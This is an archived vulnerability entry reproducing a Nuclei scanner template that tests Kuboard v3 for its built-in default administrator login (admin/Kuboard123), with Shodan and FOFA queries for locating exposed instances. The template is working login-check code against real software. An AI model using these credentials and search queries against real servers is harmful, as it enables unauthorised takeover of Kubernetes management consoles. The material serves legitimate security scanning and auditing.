---
title: 'kuboard-default-login: Kuboard - Default Login'
cve: ''
severity: 高危
type: ''
vendor: kuboard
product: kuboard
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kuboard/kuboard-default-login.yaml
biupoc_url: https://poc.biu.life/ti/SGdqBKuFRRHGrHbEJCeWUKhySm_eXID3FxeWiH0EILQ_HhIe3f4NUk9mDFlWZt9ule25BvqFW728FzU
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kuboard/kuboard-default-login.yaml
---

# kuboard-default-login: Kuboard - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SGdqBKuFRRHGrHbEJCeWUKhySm_eXID3FxeWiH0EILQ_HhIe3f4NUk9mDFlWZt9ule25BvqFW728FzU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kuboard
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Kuboard v3 creates the built-in administrator account admin with the default password Kuboard123 on first start unless KUBOARD_ADMIN_DERAULT_PASSWORD is set, and the password stays valid until it is changed.

## PoC

```yaml
id: kuboard-default-login

info:
  name: Kuboard - Default Login
  author: s4e-io
  severity: high
  description: |
    Kuboard v3 creates the built-in administrator account admin with the default password Kuboard123 on first start unless KUBOARD_ADMIN_DERAULT_PASSWORD is set, and the password stays valid until it is changed.
  reference:
    - https://kuboard.cn/install/v3/install-built-in.html
    - https://github.com/eip-work/kuboard-press/blob/master/install/v3/install-built-in.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: kuboard
    product: kuboard
    shodan-query: http.title:"Kuboard"
    fofa-query: title="Kuboard"
  tags: kuboard,kubernetes,default-login,vuln

variables:
  username: "admin"
  password: "Kuboard123"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 303'
          - 'regex("(?mi)^location:\\s*/sso/auth\\?[^\\r\\n]*client_id=kuboard-sso", header)'
        condition: and
        internal: true

  - raw:
      - |
        POST /login/password HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "json")'
          - 'contains_all(body, "\"status\":\"success\"", "\"mfaStatus\":\"NotConfigured\"")'
        condition: and
# digest: 4a0a0047304502205a9a83eb712cab75fa10433d5a903c89a0465a14be185b78c3f21812fa30bf11022100aac631de40b7d4753dd61b28dc17613adb83283aff3413b24656327c1fd53994:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_kuboard-default-login-kuboard-default-login.yaml`](../../pocs/2026/2026_kuboard-default-login-kuboard-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kuboard/kuboard-default-login.yaml
